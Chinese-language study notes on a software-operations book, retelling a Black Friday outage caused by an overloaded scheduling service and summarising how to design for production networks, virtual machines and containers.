> 黑色星期五早上：订单趋势比前一天更高。**会话数上升，但页面延迟还在 250 毫秒左右 —— 正是它该在的位置。** 作者于是放心出门跟妈妈去买做咖喱鸡的食材（感恩节剩菜做周五晚餐，周六作者想做咖喱，而最爱的泰国超市周六关门）。
> **故事当然不会这么结束 —— 电话在作者走到半个城的另一端时打来：**
> > “Good morning, Michael. This is Daniel from the site operations center.”
> > “I’m not going to like this, am I, Daniel?”
> > “**SiteScope is currently showing red on all DRPs. We’ve been doing rolling restarts of DRPs, but they’re failing immediately.** David has a conference call going and has asked for you to join the bridge.”

> [!info] 建议复习原书图表：第 133 页 - 图 6-1（SiteScope 模拟真实客户）
> 一句话概括：NYC 与 San Francisco 的 SiteScope 模拟真实客户访问 Online Store（**20 Hosts / 75 DRPs / 3,000 Threads**）。
> **核心结论：SiteScope 是外部监控 —— 它一变红，我们就知道客户买不了东西、我们正在亏钱。**（对照 Ch4 Blocked Threads：内部进程监控不足以证明可用性。）

> [!note] 术语与换算（读懂这段对话的钥匙）
> | 词 | 含义 |
> |---|---|
> | **SiteScope** | **模拟真实客户**的合成监控工具 |
> | **DRP** | ATG 站点里，页面请求由专门服务页面的实例处理。**Web 服务器通过 Dynamo Request Protocol（DRP）调用应用服务器**，因此习惯把这类「请求处理实例」统称为 DRP。一个 DRP 变红 = 某个请求处理实例停止响应页面请求 |
> | **“all DRPs red”** | **站点宕了，而且宕得很彻底 —— 以大约每小时一百万美元的速度丢订单** |
> | **“rolling restart”** | 尽快地逐个关停并重启应用服务器。**在一台宿主机上拉起全部应用服务器大约要十分钟。同时最多做四到五台宿主机，再多数据库的响应时间就会开始恶化，从而使启动过程变得更久。** |
> - 作者回复：“OK. I’ll dial in now, but **I’m thirty minutes from hands on keyboard**.” Daniel 要给他会议桥号和口令 —— **“Never mind. I’ve got it memorized.”**

#### 6.5 Vital Signs（p134）

> [!note] 事故进行 20 分钟时，团队掌握的事实
> | 指标 | 观测 |
> |---|---|
> | 会话数 | **非常高，比前一天更高** |
> | 网络带宽 | **高，但没有撞到上限** |
> | 应用服务器页面延迟 | **高** |
> | **Web / 应用 / 数据库 CPU 使用率** | **低 —— 非常低** |
> | 搜索服务器（我们惯常的嫌疑人） | **响应良好，系统指标健康** |
> | 请求处理线程 | **几乎全部忙碌，其中许多已经处理自己的请求超过五秒** |

> [!warning] 必背：为什么「平均响应时间」会骗人
> **事实上，页面延迟不只是“高” —— 因为请求正在超时，它实际上是无限的（effectively infinite）。**
> **我们的统计只显示了「已完成请求」的平均值。**
> > ⭐ **“Response time is always a lagging indicator. You can only measure the response time on requests that are done. So whatever your worst response time may be, you can’t measure it until the slowest requests finish. Requests that didn’t complete never got averaged in.”**
> > （**响应时间永远是滞后指标。你只能测量「已完成请求」的响应时间。因此无论你最差的响应时间是多少，在最慢的请求完成之前你无法测量它 —— 那些【没完成】的请求从来不会被计入平均值。**）
>
> 补充线索：除页面延迟（SiteScope 无法完成合成事务已经告诉他们了）之外，**没有一项惯常嫌疑指标显示有罪**。
> 作者开始抓取应用服务器的 thread dump，同时让在现场的顶尖工程师 **Ashok** 去查后端订单管理系统 —— **他在后端看到了和前端一样的模式：CPU 使用率低，大多数线程忙碌了很长时间。**

> [!note] 时间压力
> **此时距作者接到电话已近一小时，也就是站点宕机后 90 分钟。这不仅意味着客户的订单损失，还意味着我们快要错过解决高严重度事故的 SLA。**
> **“I hate missing an SLA. I take it personally, as do all of my colleagues.”**
> （细节：这期间妻子端来一盘感恩节剩火鸡和填料；他在汇报间隙静音手机快速扒几口。**手机电池耗尽，无绳电话也快没电了 —— 因为家里没有一部座机能插他的耳机。**）

#### 6.6 Diagnostic Tests（p135）

> [!note] 前端 thread dump 的发现
> **所有 DRP 上呈现出相同的模式：少数几个线程正在调用后端，绝大多数其他线程在等待一个「可用的、用以调用后端的连接」。这些等待的线程全部阻塞在一个资源池上 —— 一个没有超时的资源池。**
> **如果后端停止响应，那么正在调用的那几个线程永远不会返回，而那些在等待的线程永远拿不到机会去发起它们自己的调用。简而言之，每一个请求处理线程 —— 全部 3,000 个 —— 都被占着却什么也没干。这完美解释了「CPU 使用率极低」：全部 100 个 DRP 都在空转，永远等待着那个不会到来的答案。**

> [!info] 建议复习原书图表：第 135 页 - 图 6-2（前端 → 订单管理）
> 一句话概括：Online Store（20 Hosts / 75 DRPs / **3,000 Threads**） → Order Management（6 Hosts / 6 Instances / **450 Threads**）。
> **核心结论：这就是 Ch4 Unbalanced Capacities 那张图的真实事故版本 —— 3,000 线程在「力图」淹没 450 线程。**

> [!note] 后端 thread dump 的发现
> 订单管理系统的 dump 显示：**它那 450 个线程中有一批正忙于向某个外部集成点发起调用**；**其余所有线程都在阻塞等待、为了向那个外部集成点发起调用。**
> **那个系统负责家庭配送的排班（scheduling）。** 团队立刻寻呼（page）那个系统的运维团队 —— **它由另一个没有 7×24 值守的团队管理，他们轮流传呼一个寻呼机。**

#### 6.7 Call In a Specialist（p136）

> [!note] 排班系统的真相
> 大约半小时后对方支持工程师接入：
> - **原本有 4 台服务器处理排班，其中 2 台在假日周末停机维护，另有 1 台因未知原因故障。**
> > “**直到今天我也不知道，他们为什么偏偏要把维护排在那个周末！**”
> - **仅存的那台排班服务器在开始变慢和挂死之前，最多只能处理 25 个并发请求。**
> - 我们估算当时订单管理系统大概在向它发 **90 个请求**。果然，值班工程师检查那台孤零零的排班服务器时，**它卡在 100% CPU。**

> [!warning] 告警疲劳的教科书案例（必背）
> **那位工程师其实已经被高 CPU 状况寻呼过几次了，但他没有响应 —— 因为那个团队例行会被（结果总是误报的）瞬时 CPU 尖峰寻呼。所有的假阳性非常有效地训练了他们去忽略高 CPU 状况。**
> → **告警疲劳（alert fatigue）会把有效的信号也一起消灭。**

> [!info] 建议复习原书图表：第 136 页 - 图 6-3（失衡容量链条）
> 一句话概括：3,000 线程 → Order Management（450 线程）→ **Scheduling（1 Host / 1 Instance / 25 Threads）**。
> **核心结论：层级容量逐级坍缩 3000 : 450 : 25，且中间层线程还要「同时」处理前端请求与处理订单 —— 这是 Unbalanced Capacities + 集群里多米诺骨牌的最坏组合。**

> [!abstract] 压垮骆驼的最后一根稻草
> 电话会议上，业务负责人沉重地告诉我们：**营销部准备了一份新的报纸夹页，周五早上已经随报发放 —— 广告承诺「周一前所有在线订单免费送货上门」。**
> **整条线上（会议室里用免提的十五个人 + 各自工位上拨入的十来个人）在四个小时里第一次陷入了沉默。**
>
> **复盘一下当前局面**：前端（在线商城）在 100 台服务器上开 3,000 线程，流量模式已被彻底改变；它正在淹没订单管理系统（450 线程，还要在「处理前端请求」与「处理订单」之间共享）；订单管理系统又在淹没排班系统（一次勉强能处理 25 个请求）。
> **而且这会一直持续到周一。这是噩梦场景。站点宕着，而这种情况没有 playbook。我们正身处事故之中，必须即兴想出一个解法。**

#### 6.8 Compare Treatment Options（p137）

> [!note] 头脑风暴的收敛
> 很多提案被提出又被否掉 —— **通常是因为「在那类情形下应用代码的行为未知」。**
> **很快就清楚，唯一的答案是「停止发出那么多查询排班可用性的请求」。** 由于这个周末的营销活动围绕免费送货上门，来自用户的请求不会慢下来。**我们必须想办法给这些调用节流（throttle）。而订单管理系统没有任何办法做到这一点。**

> [!tip] 救命的设计巧合（康威定律的意外红利）
> 查看商城代码时发现：**它用一个「标准资源池的子类」来管理到订单管理系统的连接 —— 而且实际上，它为排班请求单独开了一个连接池。**
> - **作者不确定为什么当初这么设计，大概是康威定律（Conway’s law）的一个例子 —— 但它拯救了这一天，也拯救了这个零售周末。**
> - **正因为存在一个专用于这类连接的组件，我们就能拿这个组件当作我们的节流阀（throttle）。**
>
> **具体方案推演**：
> | 设想 | 结论 |
> |---|---|
> | 若开发者当初加了一个 `enabled` 属性 | 把它设成 false 就行 —— 可惜没有 |
> | 退而求其次 | **一个 max = 0 的资源池实际上就是被禁用的** |
> | 关键验证：池返回 `null` 而不是连接会怎样？ | 开发者答：**代码会处理这个情况，并向用户显示一条礼貌消息，说明「配送排班暂时不可用」**。→ **Good enough.** |

#### 6.9 Does the Condition Respond to Treatment?（p138）

> [!note] 第一次尝试失败 —— 然后记住了一条实现细节
> 1. 作者的一个 Perl 脚本可以设置任意组件上任意属性的值。作为实验，他**（只在一台 DRP 上）把那个资源池的 `max` 设为 0，并把 `checkoutBlockTime` 设为 0。**
> 2. **什么也没发生。行为毫无变化。**
> 3. **然后他想起：`max` 只在池「启动时」才起作用。**
> 4. 于是用另一个可以调用组件方法的脚本，**依次调用它的 `stopService()` 和 `startService()`。**
> 5. **Voilà！那台 DRP 重新开始处理请求了！There was much rejoicing.**
> 6. ⚠️ 副作用：**因为只有一台 DRP 在响应，负载管理器开始把每一个页面请求都发给那一台 DRP。它就像世界杯比赛中最后一家还开着的啤酒摊一样被挤爆了。但至少我们有了策略。**

> [!note] Recovery-Oriented Computing（p138 边栏）
> **ROC 项目是加州大学伯克利分校与斯坦福大学的联合研究项目**（http://roc.cs.berkeley.edu）。**它的基本原则是：**
> 1. **Failures are inevitable, in both hardware and software.（硬件与软件中的失效都是不可避免的。）**
> 2. **Modeling and analysis can never be sufficiently complete. A priori prediction of all failure modes is not possible.（建模与分析永远无法足够完备。先验预测所有失效模式是不可能的。）**
> 3. **Human action is a major source of system failures.（人的行为是系统失效的一个主要来源。）**
>
> **他们的研究与先前大量系统可靠性工作背道而驰**：多数工作聚焦于消除失效根源，**而 ROC 接受「失效必然发生」—— 这正是本书的一个主旋律！** 他们的研究目标是提升**面对失效时的生存能力（survivability）**。
> **这些概念在 2005 年是超前的；如今在微服务、容器与弹性伸缩的世界里，它们看起来再自然不过。**

> [!warning] 「重启组件」而非「重启服务器」的巨大价值（本章最重要的工程结论）
> 作者带着 “all DRPs” 标志再跑一遍脚本：**把 `max` 与 `checkoutBlockTime` 设为 0，然后回收（recycle）该服务。**
> - **能够重启「组件」而不是「整台服务器」，是恢复导向计算的一个关键概念。**
> - 虽然没有 ROC 设想的那种自动化水平，**我们得以在不「重启全世界」的前提下恢复服务。**
> - 对比数字：
> | 方案 | 耗时 |
> |---|---|
> | 修改配置文件 + 重启所有服务器 | **在那种负载下需要 6 小时以上** |
> | **动态重配置 + 只重启那个连接池** | **不到 5 分钟**（一旦知道该怎么做之后） |
> - **脚本跑完之后几乎立刻，我们看到用户流量开始通过。页面延迟开始下降。约 90 秒后，DRP 在 SiteScope 里全部转绿。站点回来了。**

#### 6.10 Winding Down（p139）

> [!tip] 把临时解法产品化
> 作者新写了一个脚本，把重置那个连接池 max 所需的全部动作串起来：**设置 `max` 属性 → 停服 → 重启服务。**
> **只凭一条命令，运维中心的工程师、或客户现场「指挥所」（也就是那间会议室）里的任何人，就能把最大连接数重设为它需要的任何数值。**
> - 后来他得知，**这个脚本在那个周末被持续使用。**
> - **因为把 max 设为 0 会完全禁用家庭配送，业务负责人希望：负载轻时把它调高，负载重时把它降到「一」（而不是零）。**

> [!note] 尾声
> 通话结束，作者挂断电话去给孩子们掖被子 —— 花了好一会儿。**他们满肚子的新闻：去公园、玩洒水器、在后院看到小兔子。他都想要听完。**

---

### 第 7 章 Foundations（p141）

> [!abstract] 本章主旨
> 上一章作者、客户和运维团队险险避过一场财务灾难。**“解法”并不理想 —— 我们都希望它从未发生。我的团队修不了底层问题（配送排班服务器不在我们控制范围内）。但我能诊断问题，运维中心部分缓解了它的影响。而这之所以可能，是因为我们已经对运行中的系统有良好的可见性。**
> - **当时根本没有时间在应用里加一堆日志调用。但因为有了运行时可见性，新的日志并不必要 —— 应用自己把问题暴露了出来。**
> - **为了施加解法，我们对运行中的系统行使了控制权。如果每次配置变更都要重启服务器，我们根本无法恢复。**

> [!note] 什么是 **design for production（面向生产的设计）**
> **把生产问题当作一等关切（first-class concerns）。** 包括：
> - **生产网络** —— 它可能与你的开发环境**相当不同**；
> - **日志与监控、运行时控制、安全**；
> - ⭐ **还包括为「做运维的人」而设计** —— 无论他们是专职运维团队还是与开发融合的。**运维人员也是用户。他们可能看不到你设计精美的前端，但他们要通过系统的配置、控制与监控接口与之交互。**
> > **“If your system’s front end is Disney World, then operators get to use the secret tunnels beneath the park.”**
> > （如果你的系统前端是迪士尼乐园，那么运维人员用的就是乐园地下的秘密通道。）

> [!info] 建议复习原书图表：第 142 页 - 图 7-1（分层的关注点）
> 一句话概括：**Foundation（Hardware, VMs, IP addresses, physical network）→ Instances（Services, processes, components, instance monitoring）→ Interconnect（Routing, load balancing, failover, traffic management）→ Control Plane（System monitoring, deployment, anomaly detection, features）→ Operations（Security, availability, capacity, status, communication）。**
> **核心结论：本书 Ch7 讲最底层，之后每章向外放大一圈，涵盖更广、更分布式的关切。**

> [!note] 关于 IaaS / PaaS（作者的立场）
> **你或许注意到，上图里根本没有出现 “as a service” 这个词。**
> - **“Infrastructure as a Service” 与 “Platform as a Service” 之间的界限本来就不强。随着厂商在这片地形上切片、切丁、三角测量般地来回腾挪，这些分类已经彻底崩解。**
> - **更有用的角度是看「责任分层」**：
>   1. **哪些层是完全由平台通过 API 驱动的？**
>   2. **哪些责任从运维转移到了开发者，发生在哪些层？**
>   3. **哪些责任仍然是应用级关切，哪些被挪到了软件驱动的抽象之后？**

---

#### 7.1 Networking in the Data Center and the Cloud（p142）

> [!warning] 起点
> **数据中心和云里的网络，远不止「打开一个 socket」。** 这些网络比桌面网络包含更多的冗余与安全性。**再加上一两层虚拟化，应用与服务的行为可能与它们在 IDE 这个安全围栏里完全不同。它们需要额外的工作才能在这种环境中表现正常。**

##### 7.1.1 NICs and Names（p143）

> [!note] 「hostname」的两种定义 —— 最大的网络误解之一
> | 定义 | 说明 |
> |---|---|
> | ① **操作系统用来标识自己的名字** | 就是你运行 `hostname` 命令看到的那个。管理员可以设置 hostname 与 “default search domain”，**两者的拼接称为 FQDN（fully qualified domain name）** |
> | ② **系统的「外部」名字** | 其他计算机期望用来连接这台机器的名字。程序尝试连接某个 hostname 时，**通过 DNS 解析它**（可能递归上溯到更高权威），最终返回一个 IP 地址 |

> [!warning] 两者之间没有必然一致 —— 这是很多生产事故的根源
> **没有任何保证能让机器自己的 FQDN 与 DNS 为其 IP 地址持有的 FQDN 相匹配。**
> 例子：一台机器的 FQDN 被设成 `spock.example.com`，但 DNS 里有 `mail.example.com` 和 `www.example.com` 两个映射指向它。
> **根本性的脱节在于：机器用 hostname 标识「整台机器」，而 DNS 名字标识的是「一个 IP 地址」。**
> - **多个 DNS 名字可以解析到同一个 IP 地址；**
> - **对于负载均衡服务，一个 DNS 名字也可以解析到多个 IP 地址；**
> - ⇒ **“DNS 名字 → IP 地址” 是多对多关系。但机器仍然表现得好像自己只有一个 hostname。**
>
> **许多工具和程序假定「机器自赋的 FQDN 是一个合法的、能解析回它自己的 DNS 名字」。这在开发机上大体成立，在生产服务上大体不成立。**

> [!note] 第二组多对多：**多网卡 / multihoming**
> - 一台机器可能有多个 **NIC（网卡）**。在 Linux/Mac 上跑 `ifconfig`、Windows 上跑 `ipconfig`，多半会看到好几个 NIC。
> - **每个 NIC 可以接入不同的网络，每个活动的 NIC 在其所属网络上获得一个 IP 地址 —— 这叫 multihoming（多宿主）。**
> ⭐ **“Nearly every server in a data center will be multihomed.”（数据中心里几乎每台服务器都是多宿主的。）**
> - **开发机**多网卡是为了「移动性」：一个有线网口 + 一个 Wi-Fi（都是真实硬件），外加 **loopback（回环）NIC** 这个虚拟设备处理 `127.0.0.1`。
> - **数据中心机器**多网卡则另有目的：
>   1. **通过把管理与监控分离到不同网络上来强制安全**；
>   2. **通过把高流量（例如备份）从生产流量中切分开来提升性能**。
> - ⚠️ **一个不知道多网卡存在的应用，很容易就会「从错误的网络接受连接」** —— 比如**从生产网络接受了管理类连接**，或**在备份网络上提供了生产功能**。

> [!info] 建议复习原书图表：第 144 页 - 图 7-2（一台服务器的四个网口）
> 具体拓扑：**Server（nic0–nic3）→ Switch 1（172.16.64.190）与 Switch 2（172.16.32.190）走生产；Backup Switch（10.10.1.190）走备份；Admin Switch（192.168.104.190）走管理。**
> **核心结论：同一台机器可以有多个生产接口（可做负载均衡或 failover pair，于是有多个 DNS 名字），并通过独立网段承载备份与管理流量 —— 「一台机器」在外界看来并不是「一个名字、一个 IP」。**

> [!note] 命名惯例与 bonding
> - **UNIX 惯例：驱动类型 + 数字**（Linux 是 `eth0`–`eth3`；Solaris 可能是 `ce0`–`ce3` 或 `qfe0`–`qfe3`，取决于网卡与驱动版本）。**Windows 默认会给接口长到难用的名字。**
> - ⚠️ **所以「这台机器有不止一个名字」** —— 它有自己内部的 hostname（`hostname` 命令返回的字符串），但从外部看，有多个名字能到达这台主机。
> - **bonding / teaming（绑定/成组）**：另一种常见配置，**两个接口共用一个 IP 地址。操作系统保证单个包只从一个接口出去**；可以配置为自动均衡出站流量，或偏好某条链路。
> > ⚠️ **跨不同交换机的绑定接口需要在交换机上做额外配置，否则会产生路由环路（routing loop）。“你如果在数据中心搞出一个路由环路，肯定会出名 —— 但不是那种好名声。”**
> - **备份网**：因为**备份以突发方式传输巨量数据，会堵塞生产网络**，所以好的数据中心网络设计会把备份流量切到自己的网段（有时用独立交换机，有时只是生产交换机上的独立 VLAN）。注意：**若服务器自身没有足够 I/O 带宽同时处理备份与生产流量，本机的用户仍可能受影响；但无论如何，其他应用的用户不会因这台机器在备份而遭殃。**
> - **管理网**：一项重要的安全保护 —— **诸如 SSH 这类服务可以只绑定在管理接口上，从而无法从生产网络访问。** 这在防火墙被攻破时、或服务器承载内部应用因而没有前置防火墙时都能帮上忙。

##### 7.1.2 Programming for Multiple Networks（p145）

> [!warning] 默认行为是错的
> **默认情况下，监听 socket 的应用会在「任何」接口上监听连接尝试。各种语言库总是有一个监听 socket 的「简便版本」—— 而那个简便版本就是在主机的每一个接口上都打开一个 socket。Bad news!**

```go
// Bad approach
ln, err := net.Listen("tcp", ":8080")

// Good approach
ln, err := net.Listen("tcp", "spock.example.com:8080")
```

> [!note] 必须做的事情
> **要决定绑定到哪些接口，应用必须被告知自己的名字或 IP 地址。** 这是多宿主服务器带来的重大差异：
> - 在开发环境，服务器总能调用语言版的 `getLocalHost()`；
> - **但在多宿主机器上，它只是返回与「服务器内部 hostname」相关联的那个 IP 地址 —— 依本地命名惯例的不同，这可能是任意一个接口。**
> ⇒ **需要监听 socket 的服务器应用必须增加「可配置属性」，用以定义服务器应绑定到哪些接口。**

##### 7.1.3 Outbound Connections（p145 边栏）

> [!tip] 出站连接通常不用指定接口 —— 指定了说明有问题
> **在极少数情况下，应用还必须指定流量从哪个接口离开。对于生产系统，作者把这视为宿主机的一个配置错误 —— 它意味着有多条路由通往同一目的地、且挂在不同的 NIC 上。**
> **唯一的例外是：两个连到不同交换机的 NIC 被绑定为一个接口**（例如 `en0`/`en1` 绑定到 `bond0`）。此时应用开一个出站连接不知道该用哪个接口 —— **解法是确保路由表中有一条使用 `bond0` 的默认网关。**

---

#### 7.2 Physical Hosts, Virtual Machines, and Containers（p146）

> [!abstract] 为什么这一节重要
> **在某种程度上所有机器都一样。归根结底，我们所有的软件都跑在某块被精确刻蚀过的硅片上；所有数据最终落在旋转铁锈做的玻璃盘上，或被编码在 NAND 门里微小电荷上。相似性到此为止。**
> ⭐ **一个在物理数据中心环境下工作得很好的设计，到一个容器化的云环境里可能成本过高、或彻底失败。**

##### 7.2.1 Physical Hosts（p146）

| 资源 | 现状（vs 开发机） |
|---|---|
| **CPU** | **数据中心与开发机已经趋同**：基本都是跑在 64 位模式的多核 Intel/AMD x86；时钟频率也差不多。**要说有差别，那是现在的开发机往往比数据中心里那台平均水平的披萨盒（1U 服务器）还要壮一点 —— 因为数据中心的故事讲的其实是「可消耗的硬件」** |
| **RAM** | 两个例外需要「大内存单机」：① 需要箱里装大量 RAM 的工作负载（**想想「图处理」，而不是普通 HTTP request/response 应用**）；② **GPU 计算**（有些算法是 “embarrassingly parallel”，适合跑在成千上万个向量处理核心上） |
| **存储** | 数据中心存储形式繁多。**大部分有用存储并不直接落在各台主机上 —— 事实上你的开发机的存储可能比你的数据中心主机更多。典型的数据中心主机只有足够存放一批虚拟机镜像 + 提供一些快速本地持久空间的量；大部分大容量空间会以 SAN 或 NAS 形式提供。** |

> [!warning] 关于 SAN vs NAS 的一句狠话与实践建议
> **“Don’t be fooled by the similarity in those acronyms. Bloody trench wars have been fought between the two camps.”**（别被这两个缩写的相似之处骗了 —— 两阵营之间打过血腥的堑壕战。）
> **但对跑在主机上的应用来说，它们都只是「又一个挂载点或盘符」。你的应用不必太在意存储说哪种协议 —— 只要量一下吞吐就知道自己在面对什么。**
> **工具推荐：`Bonnie 64`（https://sourceforge.net/projects/bonnie64）能以最小的麻烦给你一个合理的视图。**

> [!note] 结论
> **总的来说，今天的图景比过去简单得多。对多数应用而言，「面向生产硬件而设计」就等于「构建成能水平扩展」。** 留意那些专门化工作负载并把它们挪到专门的机器上。**但在大多数情况下，我们的应用不会直接跑在硬件上 —— 2000 年代初的虚拟化浪潮没有放过任何一台机器。**

##### 7.2.2 Virtual Machines in the Data Center（p147）

> [!note] 承诺与现实的对照
> | 承诺对象 | 承诺内容 |
> |---|---|
> | **开发者** | 在数据中心令人眼花缭乱的各种物理配置之上，提供一个**统一的硬件外观** |
> | **数据中心管理者** | 遏制“服务器蔓延（server sprawl）”，把那些跑在 5% 利用率上的多余 Web 服务器打包进**高密度、高利用率、易管理**的整体 |
>
> “ Guess which story turned out to be more compelling? ”（猜猜哪个故事最终更有说服力？）

> [!warning] 副作用：性能不可预测 + 资源超额订阅（over­subscribe）
> - **一台物理机上可能驻留许多虚拟机。VM 在主机之间迁移很少见，因为对 guest 是破坏性的。**（术语：**host OS** 是真正跑在硬件上并提供虚拟化特性的那个；**guest OS** 跑在虚拟机里。）
> - ⭐ **物理主机通常是被超额订阅的。** 具体例子：**物理机有 16 核，但分配给其上各 VM 的总核数是 32 → 这台机器就是「200% subscribed」或「100% oversubscribed」。**
> - **如果所有这些应用纯粹因为随机巧合在同一时刻收到请求，那么 CPU 就不够分了。**
> - **主机上几乎任何资源都可能被超额订阅，尤其是 CPU、RAM 和网络。无论哪种资源，结果总是一样的：VM 之间争用 + 大家随机变慢。guest OS 几乎无法监测到这一点。**

> [!note] 为 VM 设计应用时必须留意的三个坑
> 1. **需要「整个集群同步响应」才能推进工作的分布式编程技术**；
> 2. **“特殊”机器，例如 cluster manager 或 lock manager** —— 除非另一台机器**无需重新配置**就能接管；
> 3. **对请求或事件顺序的微妙依赖** —— 没有谁会把它设计进系统，但它可能会意外地潜入。

> [!warning] ⭐ VM 让「时钟」这件事恶化到无法忽视（必背）
> **大多数程序员心里的时钟模型是「单调且连续的（monotonic and sequential）」** —— 采样时钟可以得到两次相同的值，但绝不会得到比前一次更小的值。
> **事实证明，这对【物理机】上的时钟甚至都不成立。而在虚拟机上会糟糕得多：**
> - **在两次读取时钟之间，虚拟机可能被挂起一段不定长的真实时间；**
> - **它甚至可能被迁移到另一台物理主机，而那台主机相对原主机存在时钟偏移（clock skew）；**
> - ⇒ **虚拟机上的时钟既不必然单调，也不必然连续。**
> - 虚拟化工具试图打补丁：让 VM 在醒来时与宿主机通信以更新自己的 OS 时钟。**这保持了 VM 的 OS 时钟与 host 的 OS 时钟同步 —— 但从应用视角看，这让时钟跳动得更厉害。**
>
> > **“The bottom line is: don’t trust the OS clock. If external, human time is important, use an external source like a local NTP server.”**
> > （**底线：不要信任 OS 时钟。如果「外部的人类时间」很重要，就用外部时间源，例如本地 NTP 服务器。**）

##### 7.2.3 Containers in the Data Center（p149）

> [!note] 容器为何入侵数据中心
> **“Containers have invaded the data center, pushed there by developer insistence.”**（容器在开发者的一再坚持下入侵了数据中心。）
> 承诺：把虚拟机的**进程隔离与打包**同**开发者友好的构建流程**合在一起。
> > **“The container hypothesis says, ‘I’ll never again have to ask if production matches QA.’”**

> [!warning] 容器的四个硬约束
| 约束 | 说明 |
|---|---|
| **短命身份** | **任何单个容器只有短生命周期的身份 → 不应按实例做逐台配置。** ⚠️ **这会让老一代监控系统很难过（作者点名 Nagios）：每加/减一台机器都要重配并重启监控系统** |
| **几乎没有本地存储** | **因此应用必须依赖外部存储来放文件、数据，甚至缓存** |
| ⭐ **网络是最难的部分** | **默认情况下，容器不会把它的任何端口（在它自己的虚拟接口上）暴露给宿主机。你可以有选择地把端口从容器转发到宿主机，但之后你还是得把它们从一台主机连到另一台主机。**<br>**正在形成的常见模式是 overlay network（覆盖网络）：用 VLAN 在「仅容器之间」创建一张虚拟网络。覆盖网络有自己的 IP 地址空间，并用跑在主机上的软件交换机自己做路由。在覆盖网络内部，某些控制平面软件统一管理容器、VLAN、IP 与名字这一整套。 |
| **调度（把足够多正确类型的容器实例放在正确的机器上）** | **容器天生来去匆匆 —— 它的吸引力之一就是极快的启动时间（想想毫秒而不是分钟）** —— 于是**容器实例会像量子泡沫一样在你所有主机上咕噜咕噜地涌动。手工操作容器是荒谬的。**<br>解法：把这件事委派给另一块控制平面软件 —— **我们描述自己期望的容器配置（load out），软件把「容器蛋白霜」抹到物理主机上。** ⭐ **控制软件还应该了解主机的地理分布 —— 这样它既能按区域分配实例以获得低延迟，又能在你失去一个数据中心时维持可用性。** |

> [!note] 编排之争与“数据中心操作系统”
> **同一套软件既调度容器实例、又管理它们的网络设置，看起来很自然，对吧？** 数据中心跑容器的解决方案正在涌现，**当时尚无主导者，但 Kubernetes、Mesos 与 Docker Swarm 正在同时攻击「网络」和「分配」这两个问题。谁先解决这个问题，谁就能真正宣称获得「数据中心操作系统」的头衔。**

> [!tip] 为容器设计应用的四条清单
> 1. **整个容器镜像要在环境之间搬运，所以镜像里不能装诸如生产数据库凭证这类东西 —— 凭证必须提供给容器。** **一个 12-factor app 天然处理这一点。** 若你不用这种风格，**考虑在启动容器时注入配置。无论哪种，都去研究一下 password vaulting（密码保险库）。**
> 2. **第二件要外置的是网络。容器镜像里不应包含主机名或端口号** —— 因为这需要在容器镜像保持不变的前提下动态变化。**容器之间的连接全部由控制平面在启动它们时建立。**
> 3. ⭐ **容器意在快速启停。避免冗长的启动或初始化序列。** **有些生产服务器要花好几分钟加载引用数据或预热缓存 —— 它们不适合容器。目标：总启动时间一秒。**
> 4. ⭐ **在容器里调试应用出了名地难 —— 光是拿到日志文件就很挑战。更别想去搞清楚为什么某个 socket 被打开太久了。容器化的应用比普通应用更需要把遥测数据发到外部的数据收集器。**

##### 7.2.4 Virtual LANs for Virtual Machines（p150 边栏）

> [!note] VLAN / VXLAN 速查
> | 技术 | 机制 | 关键数字 |
> |---|---|---|
> | **VLAN** | **在单根网线（wire）上复用以太网帧**，但让交换机把它们当成来自完全不同的网络 | **VLAN tag 是 1 到 4,094 之间的一个数字**，嵌在头部的物理路由部分。**你遇到的每一个网络都支持 VLAN** |
> | **VXLAN** | 同样的思路，但跑在 “layer 3”（**在主机上对 IP 可见**） | **它在 IP 头部里多用 24 bit → 一张物理网络上可以跑 1,600 万个以上的 VXLAN** |
>
> - 运行 NIC 的操作系统可以创建一个**指派给某个虚拟 LAN 的虚拟设备**；该设备发出的所有包都会带上那个 VLAN ID；**这也意味着该虚拟设备必须在分配给该 VLAN 的子网里有自己的 IP 地址。**
> - **过去这都是网络工程师在数据中心里拉线的地盘。虚拟化与容器越来越多地依赖软件交换机来处理动态更新。** 常见做法是**在主机上跑软件交换机，给容器呈现一个完整的网络环境**，它做到三件事：
>   1. **让容器“相信”自己处在隔离的网络上**；
>   2. **通过虚拟 IP 支持负载均衡**；
>   3. **用防火墙作为通向外部网络的网关。**
> - ⚠️ **在这项技术成熟之前，我们的容器系统必须自己提供负载均衡，并且必须被告知它们的 peer 在哪些 IP 地址和端口上。**

##### 7.2.5 The 12-Factor App（p151 边栏）

> [!note] 出处与价值
> **最初由 Heroku 的工程师创建**（https://12factor.net），是对「云原生、可扩展、可部署应用」的一份精炼描述。**即使你不跑在云上，它也是一份出色的应用开发者 checklist。**
> 这些 “factors” 指出了部署的各种潜在障碍，并为每一条给出推荐解法：

| Factor | 推荐解法 |
|---|---|
| **Codebase** | 在版本控制中追踪一份 codebase；把**同一个构建**部署到每个环境 |
| **Dependencies** | 显式声明并隔离依赖 |
| **Config** | **把配置存在环境中** |
| **Backing services** | 把后端服务当作附加资源（attached resources） |
| **Build, release, run** | 严格分离构建阶段与运行阶段 |
| **Processes** | 把应用作为一个或多个**无状态进程**执行 |
| **Port binding** | 通过端口绑定导出服务 |
| **Concurrency** | 通过进程模型横向扩展 |
| **Disposability** | **通过快速启动与优雅关停最大化鲁棒性** |
| **Dev/prod parity** | 让开发、staging 与生产尽可能相似 |
| **Logs** | 把日志当作事件流 |
| **Admin processes** | 把管理/运维任务当作一次性进程运行 |

##### 7.2.6 Virtual Machines in the Cloud（p152）

> [!note] 作者写作时的格局判断
> **AWS 是遥遥领先的 dominant 云平台。Google Cloud 正在凭借有吸引力的定价模型获取 traction，但它的工作负载离追上 AWS 还有很长的路。不过世界变化很快 —— 尽管高级云特性确实助长锁定，计算与存储容量的可替代性仍相当强。**

> [!warning] ⭐ 三个反直觉的判断（必背）
> 1. **传统应用在云里确实能跑。不管我们怎么评价 “lift and shift”，它们确实能跑。尽管如此，云原生系统会有更好的运维特性 —— 尤其在可用性与成本方面。**
> 2. **云里的任何单台虚拟机，其可用性都低于任何单台物理机**（假设数据中心工程与运维水平相当）。
>    - 用“活动部件”来推理就明白了：**云 VM 跑在一台物理主机之上，但中间多了一个操作系统。**
>    - **它可以被管理 API（也就是「控制平面」软件）在毫无通知的情况下启动或停止。**
>    - **它还与其他 VM 共享物理主机并可能争用资源。**
>    - 在 AWS 跑久了你会遇到**毫无理由就被杀掉的 VM**；若你有长驻 VM，甚至会收到 AWS 通知要求重启（或后果自负！）。
> 3. **机器身份是短暂的：一台机器的 ID 和它的 IP 地址只在它持续运行期间存在。**
